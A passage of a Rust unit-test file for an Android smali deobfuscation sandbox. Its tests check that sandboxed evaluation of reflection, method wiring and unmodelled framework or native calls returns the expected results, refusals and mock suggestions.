    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getParameterTypes()[Ljava/lang/Class;
    move-result-object v5
    array-length v5, v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v5, "#"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getModifiers()I
    move-result v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v5, ";"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    add-int/lit8 v3, v3, 0x1
    goto :loop
    :done
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static inspectPublicMethods()Ljava/lang/String;
    .registers 6
    const-class v0, Ltest/ReflSub;
    invoke-virtual {v0}, Ljava/lang/Class;->getMethods()[Ljava/lang/reflect/Method;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    array-length v2, v0
    const/4 v3, 0x0
    :loop
    if-ge v3, v2, :done
    aget-object v4, v0, v3
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getDeclaringClass()Ljava/lang/Class;
    move-result-object v5
    invoke-virtual {v5}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "."
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, ";"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    add-int/lit8 v3, v3, 0x1
    goto :loop
    :done
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static inspectDeclaredFields()Ljava/lang/String;
    .registers 6
    const-class v0, Ltest/ReflSub;
    invoke-virtual {v0}, Ljava/lang/Class;->getDeclaredFields()[Ljava/lang/reflect/Field;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    array-length v2, v0
    const/4 v3, 0x0
    :loop
    if-ge v3, v2, :done
    aget-object v4, v0, v3
    invoke-virtual {v4}, Ljava/lang/reflect/Field;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, ":"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/reflect/Field;->getType()Ljava/lang/Class;
    move-result-object v5
    invoke-virtual {v5}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "#"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/reflect/Field;->getModifiers()I
    move-result v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v5, "@"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/reflect/Field;->getDeclaringClass()Ljava/lang/Class;
    move-result-object v5
    invoke-virtual {v5}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, ";"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    add-int/lit8 v3, v3, 0x1
    goto :loop
    :done
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static inspectPublicFields()Ljava/lang/String;
    .registers 6
    const-class v0, Ltest/ReflSub;
    invoke-virtual {v0}, Ljava/lang/Class;->getFields()[Ljava/lang/reflect/Field;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    array-length v2, v0
    const/4 v3, 0x0
    :loop
    if-ge v3, v2, :done
    aget-object v4, v0, v3
    invoke-virtual {v4}, Ljava/lang/reflect/Field;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, ";"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    add-int/lit8 v3, v3, 0x1
    goto :loop
    :done
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"##;

#[test]
fn w11a_sandbox_read_only_program_reflection() {
    with_smali(
        &[
            ("ReflBase.smali", REFLECT_BASE_SMALI),
            ("ReflSub.smali", REFLECT_SUB_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);

            // 1. Class.getDeclaredMethods + Method.getName/getReturnType/getParameterTypes/getModifiers
            let m_dm = find_method(
                p,
                "Ltest/ReflSub;",
                "inspectDeclaredMethods",
                "()Ljava/lang/String;",
            );
            let r_dm = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_dm, vec![])),
            );
            assert_eq!(r_dm.response.status, EvalStatus::Returned, "{r_dm:?}");
            let dm_text = wire_text(r_dm.response.value.as_ref().unwrap());
            // public static = 0x1 | 0x8 = 9; private = 0x2 = 2. Constructors excluded!
            assert!(dm_text.contains("alpha:boolean/2#9;"), "{dm_text}");
            assert!(dm_text.contains("hidden:void/0#2;"), "{dm_text}");
            assert!(!dm_text.contains("<init>"), "{dm_text}");
            assert!(!dm_text.contains("<clinit>"), "{dm_text}");

            // 2. Class.getMethods walks public superclass methods and skips private ones.
            let m_pm = find_method(
                p,
                "Ltest/ReflSub;",
                "inspectPublicMethods",
                "()Ljava/lang/String;",
            );
            let r_pm = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_pm, vec![])),
            );
            assert_eq!(r_pm.response.status, EvalStatus::Returned, "{r_pm:?}");
            let pm_text = wire_text(r_pm.response.value.as_ref().unwrap());
            assert!(pm_text.contains("test.ReflSub.alpha;"), "{pm_text}");
            assert!(pm_text.contains("test.ReflBase.inheritedPub;"), "{pm_text}");
            assert!(!pm_text.contains("hidden"), "{pm_text}");
            assert!(!pm_text.contains("inheritedPriv"), "{pm_text}");

            // 3. Class.getDeclaredFields + Field.getName/getType/getModifiers/getDeclaringClass
            let m_df = find_method(
                p,
                "Ltest/ReflSub;",
                "inspectDeclaredFields",
                "()Ljava/lang/String;",
            );
            let r_df = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_df, vec![])),
            );
            assert_eq!(r_df.response.status, EvalStatus::Returned, "{r_df:?}");
            let df_text = wire_text(r_df.response.value.as_ref().unwrap());
            // public static final = 0x1 | 0x8 | 0x10 = 25; private = 2.
            assert!(
                df_text.contains("TAG:java.lang.String#25@test.ReflSub;"),
                "{df_text}"
            );
            assert!(df_text.contains("secret:int#2@test.ReflSub;"), "{df_text}");

            // 4. Class.getFields walks public superclass fields and excludes private ones.
            let m_pf = find_method(
                p,
                "Ltest/ReflSub;",
                "inspectPublicFields",
                "()Ljava/lang/String;",
            );
            let r_pf = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_pf, vec![])),
            );
            assert_eq!(r_pf.response.status, EvalStatus::Returned, "{r_pf:?}");
            let pf_text = wire_text(r_pf.response.value.as_ref().unwrap());
            assert!(pf_text.contains("TAG;"), "{pf_text}");
            assert!(pf_text.contains("basePub;"), "{pf_text}");
            assert!(!pf_text.contains("secret"), "{pf_text}");
            assert!(!pf_text.contains("basePriv"), "{pf_text}");

            // 5. PureFold still refuses Class.getDeclaredMethods (100% untouched!).
            let facts = EvalFacts::new();
            let opts = DeobfOptions::default();
            let cx = EvalCx {
                program: p,
                facts: &facts,
                opts: &opts,
                lift: &lift,
            };
            let mut ev = Evaluator::new(cx);
            let mut fuel = Fuel::new(100_000);
            let pf = ev.call(
                &RootCall {
                    site: m_dm,
                    kind: InvokeKind::Static,
                    method: m_dm,
                    args: vec![],
                },
                &mut fuel,
            );
            assert!(
                pf.result.is_err(),
                "PureFold must not run sandbox getDeclaredMethods, got {:?}",
                pf.result
            );
        },
    )
    .expect("smali test ran");
}

const MISSING_ENV_SMALI: &str = r#".class public Ltest/MissingEnvTarget;
.super Ljava/lang/Object;

.method public static readDeviceId()Ljava/lang/String;
    .registers 2
    const/4 v0, 0x0
    const-string v1, "bluetooth_address"
    invoke-static {v0, v1}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static native decryptBytes([B)[B
.end method

.method public static callNativeBytes()[B
    .registers 1
    const/4 v0, 0x0
    invoke-static {v0}, Ltest/MissingEnvTarget;->decryptBytes([B)[B
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w11a_missing_env_diagnostics_in_sandbox_report() {
    with_smali(&[("MissingEnvTarget.smali", MISSING_ENV_SMALI)], |p| {
        let lift = lift_fn(p);

        // 1. Unmodelled framework method produces MissingEnvKind::Method with exact descriptor & suggested_mock.
        let m_fw = find_method(
            p,
            "Ltest/MissingEnvTarget;",
            "readDeviceId",
            "()Ljava/lang/String;",
        );
        let rep = eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(base_req(m_fw, vec![])));
        assert_eq!(rep.response.status, EvalStatus::Refused, "{rep:?}");
        assert_eq!(rep.missing_env.len(), 1, "{:?}", rep.missing_env);
        let diag = &rep.missing_env[0];
        assert_eq!(diag.kind, MissingEnvKind::Method);
        assert_eq!(diag.class, "Landroid/provider/Settings$Secure;");
        assert_eq!(diag.name, "getString");
        assert_eq!(
            diag.descriptor,
            "(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;"
        );
        assert_eq!(
            diag.caller.as_deref(),
            Some("Ltest/MissingEnvTarget;->readDeviceId()Ljava/lang/String;")
        );
        assert_eq!(
            diag.suggested_mock,
            "--mock 'Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;=str:0000000000000000'"
        );

        // 2. Native program method produces MissingEnvKind::NativeMethod with `[B` -> `bytes:hex:` suggestion.
        let m_nat = find_method(p, "Ltest/MissingEnvTarget;", "callNativeBytes", "()[B");
        let rep_nat =
            eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(base_req(m_nat, vec![])));
        assert_eq!(rep_nat.response.status, EvalStatus::Refused, "{rep_nat:?}");
        assert_eq!(rep_nat.missing_env.len(), 1, "{:?}", rep_nat.missing_env);
        let nd = &rep_nat.missing_env[0];
        assert_eq!(nd.kind, MissingEnvKind::NativeMethod);
        assert_eq!(nd.class, "Ltest/MissingEnvTarget;");
        assert_eq!(nd.name, "decryptBytes");
        assert_eq!(nd.descriptor, "([B)[B");
        assert_eq!(
            nd.caller.as_deref(),
            Some("Ltest/MissingEnvTarget;->callNativeBytes()[B")
        );
        assert_eq!(
            nd.suggested_mock,
            "--mock 'Ltest/MissingEnvTarget;->decryptBytes([B)[B=bytes:hex:'"
        );
    })
    .expect("smali test ran");
}

// =========================================================================
// Wave 11 Review Fixes: MAJOR #6, MAJOR #7, MINOR #8
// =========================================================================

const WIRE_BASE_SMALI: &str = r#".class public Ltest/WireBase;
.super Ljava/lang/Object;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public tag()Ljava/lang/String;
    .registers 1
    const-string v0, "base"
    return-object v0
.end method
"#;

const WIRE_SUB_SMALI: &str = r#".class public Ltest/WireSub;
.super Ltest/WireBase;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ltest/WireBase;-><init>()V
    return-void
.end method

.method public tag()Ljava/lang/String;
    .registers 3
    invoke-super {p0}, Ltest/WireBase;->tag()Ljava/lang/String;
    move-result-object v0
    const-string v1, "+sub"
    invoke-virtual {v0, v1}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public callSuperDirectly()Ljava/lang/String;
    .registers 2
    invoke-super {p0}, Ltest/WireBase;->tag()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static hookSubTag(Ltest/WireSub;)Ljava/lang/String;
    .registers 1
    const-string v0, "wired-sub"
    return-object v0
.end method

.method public static invokeVirtualViaBase()Ljava/lang/String;
    .registers 1
    new-instance v0, Ltest/WireSub;
    invoke-direct {v0}, Ltest/WireSub;-><init>()V
    invoke-virtual {v0}, Ltest/WireBase;->tag()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static invokeSuperViaSub()Ljava/lang/String;
    .registers 1
    new-instance v0, Ltest/WireSub;
    invoke-direct {v0}, Ltest/WireSub;-><init>()V
    invoke-virtual {v0}, Ltest/WireSub;->callSuperDirectly()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static fmt(I)Ljava/lang/String;
    .registers 2
    const-string v0, "ok"
    return-object v0
.end method

.method public static callFmt(I)Ljava/lang/String;
    .registers 2
    invoke-static {p0}, Ltest/WireSub;->fmt(I)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static badLongToInt(J)I
    .registers 3
    const/4 v0, 0x7
    return v0
.end method

.method public static badIntToInt(I)I
    .registers 2
    const/4 v0, 0x7
    return v0
.end method

.method public static badLongToStr(J)Ljava/lang/String;
    .registers 3
    const-string v0, "bad"
    return-object v0
.end method

.method public instanceInt(I)I
    .registers 2
    return p1
.end method

.method public static badNonRefRecv(II)I
    .registers 3
    add-int v0, p0, p1
    return v0
.end method

.method public static callInstanceInt(I)I
    .registers 3
    new-instance v0, Ltest/WireSub;
    invoke-direct {v0}, Ltest/WireSub;-><init>()V
    invoke-virtual {v0, p0}, Ltest/WireSub;->instanceInt(I)I
    move-result v1
    return v1
.end method
"#;

#[test]
fn w11_major6_wire_gates_super_direct_and_validates_types() {
    with_smali(
        &[
            ("WireBase.smali", WIRE_BASE_SMALI),
            ("WireSub.smali", WIRE_SUB_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let sub_tag_wire = MethodWire::new(
                MemberKey::new("Ltest/WireSub;", "tag", "()Ljava/lang/String;"),
                MemberKey::new(
                    "Ltest/WireSub;",
                    "hookSubTag",
                    "(Ltest/WireSub;)Ljava/lang/String;",
                ),
            );

            // (a1) invoke-virtual through base class DOES hit subclass wire on runtime class WireSub.
            let m_virt = find_method(
                p,
                "Ltest/WireSub;",
                "invokeVirtualViaBase",
                "()Ljava/lang/String;",
            );
            let rep_virt = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_virt, vec![]))
                    .with_method_wire(sub_tag_wire.clone()),
            );
            assert_eq!(
                rep_virt.response.status,
                EvalStatus::Returned,
                "{rep_virt:?}"
            );
            assert_eq!(
                wire_text(rep_virt.response.value.as_ref().unwrap()),
                "wired-sub"
            );

            // (a2) invoke-super on WireSub receiver is NOT hijacked by WireSub's wire.
            let m_super = find_method(
                p,
                "Ltest/WireSub;",
                "invokeSuperViaSub",
                "()Ljava/lang/String;",
            );
            let rep_super = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_super, vec![])).with_method_wire(sub_tag_wire),
            );
            assert_eq!(
                rep_super.response.status,
                EvalStatus::Returned,
                "{rep_super:?}"
            );
            assert_eq!(
                wire_text(rep_super.response.value.as_ref().unwrap()),
                "base"
            );

            // (b) Mismatched param/return types refuse cleanly with Unmodelled.
            let m_fmt = find_method(p, "Ltest/WireSub;", "callFmt", "(I)Ljava/lang/String;");
            for (repl_name, repl_desc) in [
                ("badLongToInt", "(J)I"),
                ("badIntToInt", "(I)I"),
                ("badLongToStr", "(J)Ljava/lang/String;"),
            ] {
                let rep = eval_sandbox_report(
                    p,
                    &lift,
                    None,
                    None,
                    SandboxRequest::new(base_req(m_fmt, vec![WireValue::Int(5)])).with_method_wire(
                        MethodWire::new(
                            MemberKey::new("Ltest/WireSub;", "fmt", "(I)Ljava/lang/String;"),
                            MemberKey::new("Ltest/WireSub;", repl_name, repl_desc),
                        ),
                    ),
                );
                assert_eq!(
                    rep.response.status,
                    EvalStatus::Refused,
                    "{repl_name}{repl_desc} must refuse: {rep:?}"
                );
            }

            // Instance (I)I wired to static (II)I where slot 0 is primitive I instead of reference.
            let m_inst = find_method(p, "Ltest/WireSub;", "callInstanceInt", "(I)I");
            let rep_nonref = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_inst, vec![WireValue::Int(3)])).with_method_wire(
                    MethodWire::new(
                        MemberKey::new("Ltest/WireSub;", "instanceInt", "(I)I"),
                        MemberKey::new("Ltest/WireSub;", "badNonRefRecv", "(II)I"),
                    ),
                ),
            );
            assert_eq!(
                rep_nonref.response.status,
                EvalStatus::Refused,
                "non-ref receiver slot 0 must refuse: {rep_nonref:?}"
            );
        },
    )
    .expect("smali test ran");
}

const R1_PUB_IFACE_SMALI: &str = r#".class public interface abstract Ltest/r1/PubIface;
.super Ljava/lang/Object;

.method public static ifaceStatic()Ljava/lang/String;
    .registers 1
    const-string v0, "iface-static"
    return-object v0
.end method

.method public abstract ifaceInst()Ljava/lang/String;
.end method
"#;

const R1_PUB_BASE_SMALI: &str = r#".class public Ltest/r1/PubBase;
.super Ljava/lang/Object;

.field public shadow:I

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public baseHello()Ljava/lang/String;
    .registers 1
    const-string v0, "from-base"
    return-object v0
.end method

.method public static makeSub()Ljava/lang/Object;
    .registers 1
    new-instance v0, Ltest/r1/PkgSub;
    invoke-direct {v0}, Ltest/r1/PkgSub;-><init>()V
    return-object v0
.end method
"#;

const R1_PKG_SUB_SMALI: &str = r#".class Ltest/r1/PkgSub;
.super Ltest/r1/PubBase;
.implements Ltest/r1/PubIface;

.field public shadow:I

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ltest/r1/PubBase;-><init>()V
    return-void
.end method

.method private constructor <init>(I)V
    .registers 2
    invoke-direct {p0}, Ltest/r1/PubBase;-><init>()V
    return-void
.end method

.method protected constructor <init>(Ljava/lang/String;)V
    .registers 2
    invoke-direct {p0}, Ltest/r1/PubBase;-><init>()V
    return-void
.end method

.method public ifaceInst()Ljava/lang/String;
    .registers 1
    const-string v0, "impl"
    return-object v0
.end method
"#;

const R2_CALLER_SMALI: &str = r#".class public Ltest/r2/ReflectCaller;
.super Ljava/lang/Object;

.method public static subMethods()Ljava/lang/String;
    .registers 6
    const-class v0, Ltest/r1/PkgSub;
    invoke-virtual {v0}, Ljava/lang/Class;->getMethods()[Ljava/lang/reflect/Method;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    array-length v2, v0
    const/4 v3, 0x0
    :loop
    if-ge v3, v2, :done
    aget-object v4, v0, v3
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getDeclaringClass()Ljava/lang/Class;
    move-result-object v5
    invoke-virtual {v5}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "."
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, ";"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    add-int/lit8 v3, v3, 0x1
    goto :loop
    :done
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static ifaceOwnMethods()Ljava/lang/String;
    .registers 6
    const-class v0, Ltest/r1/PubIface;
    invoke-virtual {v0}, Ljava/lang/Class;->getMethods()[Ljava/lang/reflect/Method;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    array-length v2, v0
    const/4 v3, 0x0
    :loop
    if-ge v3, v2, :done
    aget-object v4, v0, v3
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getDeclaringClass()Ljava/lang/Class;
    move-result-object v5
    invoke-virtual {v5}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "."
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, ";"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    add-int/lit8 v3, v3, 0x1
    goto :loop
    :done
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static subShadowedFields()Ljava/lang/String;
    .registers 6
    const-class v0, Ltest/r1/PkgSub;
    invoke-virtual {v0}, Ljava/lang/Class;->getFields()[Ljava/lang/reflect/Field;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    array-length v2, v0
    const/4 v3, 0x0
    :loop
    if-ge v3, v2, :done
    aget-object v4, v0, v3
    invoke-virtual {v4}, Ljava/lang/reflect/Field;->getDeclaringClass()Ljava/lang/Class;
    move-result-object v5
    invoke-virtual {v5}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "."
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/reflect/Field;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, ";"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    add-int/lit8 v3, v3, 0x1
    goto :loop
    :done
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static invokeInheritedOnPkgSub()Ljava/lang/String;
    .registers 6
    invoke-static {}, Ltest/r1/PubBase;->makeSub()Ljava/lang/Object;
    move-result-object v0
    const-class v1, Ltest/r1/PkgSub;
    invoke-virtual {v1}, Ljava/lang/Class;->getMethods()[Ljava/lang/reflect/Method;
    move-result-object v1
    array-length v2, v1
    const/4 v3, 0x0
    :loop
    if-ge v3, v2, :not_found
    aget-object v4, v1, v3
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getName()Ljava/lang/String;
    move-result-object v5
    const-string v2, "baseHello"
    invoke-virtual {v5, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    move-result v5
    if-eqz v5, :next
    const/4 v5, 0x0
    new-array v5, v5, [Ljava/lang/Object;
    invoke-virtual {v4, v0, v5}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v0
    check-cast v0, Ljava/lang/String;
    return-object v0
    :next
    array-length v2, v1
    add-int/lit8 v3, v3, 0x1
    goto :loop
    :not_found
    const-string v0, "missing"
    return-object v0
.end method

.method public static ctorModifiers()Ljava/lang/String;
    .registers 6
    const-class v0, Ltest/r1/PkgSub;
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const/4 v2, 0x0
    new-array v2, v2, [Ljava/lang/Class;
    invoke-virtual {v0, v2}, Ljava/lang/Class;->getDeclaredConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v2
    invoke-virtual {v2}, Ljava/lang/reflect/Constructor;->getModifiers()I
    move-result v2
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v2, ","
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v2, 0x1
    new-array v2, v2, [Ljava/lang/Class;
    const/4 v3, 0x0
    sget-object v4, Ljava/lang/Integer;->TYPE:Ljava/lang/Class;
    aput-object v4, v2, v3
    invoke-virtual {v0, v2}, Ljava/lang/Class;->getDeclaredConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v2
    invoke-virtual {v2}, Ljava/lang/reflect/Constructor;->getModifiers()I
    move-result v2
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v2, ","
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v2, 0x1
    new-array v2, v2, [Ljava/lang/Class;
    const/4 v3, 0x0
    const-class v4, Ljava/lang/String;
    aput-object v4, v2, v3
    invoke-virtual {v0, v2}, Ljava/lang/Class;->getDeclaredConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v2
    invoke-virtual {v2}, Ljava/lang/reflect/Constructor;->getModifiers()I
    move-result v2
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w11_major7_sandbox_reflection_interface_static_shadowed_fields_rehoming_ctor_mods() {
    with_smali(
        &[
            ("PubIface.smali", R1_PUB_IFACE_SMALI),
            ("PubBase.smali", R1_PUB_BASE_SMALI),
            ("PkgSub.smali", R1_PKG_SUB_SMALI),
            ("ReflectCaller.smali", R2_CALLER_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);

            // 1. Superinterface public static methods are excluded from implementing class getMethods(),
            //    while the interface's own getMethods() retains them.
            let m_sub_methods = find_method(
                p,
                "Ltest/r2/ReflectCaller;",
                "subMethods",
                "()Ljava/lang/String;",
            );
            let r_sub = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_sub_methods, vec![])),
            );
            assert_eq!(r_sub.response.status, EvalStatus::Returned, "{r_sub:?}");
            let sub_text = wire_text(r_sub.response.value.as_ref().unwrap());
            assert!(
                !sub_text.contains("ifaceStatic"),
                "superinterface static method must be excluded: {sub_text}"
            );
            assert!(sub_text.contains("test.r1.PkgSub.ifaceInst;"), "{sub_text}");
            assert!(
                sub_text.contains("test.r1.PubBase.baseHello;"),
                "{sub_text}"
            );

            let m_iface_methods = find_method(
                p,
                "Ltest/r2/ReflectCaller;",
                "ifaceOwnMethods",
                "()Ljava/lang/String;",
            );
            let r_iface = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_iface_methods, vec![])),
            );
            assert_eq!(r_iface.response.status, EvalStatus::Returned, "{r_iface:?}");
            let iface_text = wire_text(r_iface.response.value.as_ref().unwrap());
            assert!(
                iface_text.contains("test.r1.PubIface.ifaceStatic;"),
                "{iface_text}"
            );

            // 2. Shadowed superclass public fields are both returned by getFields().
            let m_fields = find_method(
                p,
                "Ltest/r2/ReflectCaller;",
                "subShadowedFields",
                "()Ljava/lang/String;",
            );
            let r_fields = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_fields, vec![])),
            );
            assert_eq!(
                r_fields.response.status,
                EvalStatus::Returned,
                "{r_fields:?}"
            );
            let fields_text = wire_text(r_fields.response.value.as_ref().unwrap());
            assert!(
                fields_text.contains("test.r1.PkgSub.shadow;"),
                "{fields_text}"
            );
            assert!(
                fields_text.contains("test.r1.PubBase.shadow;"),
                "{fields_text}"
            );

            // 3. Re-homed public superclass method on package-private subclass is invocable
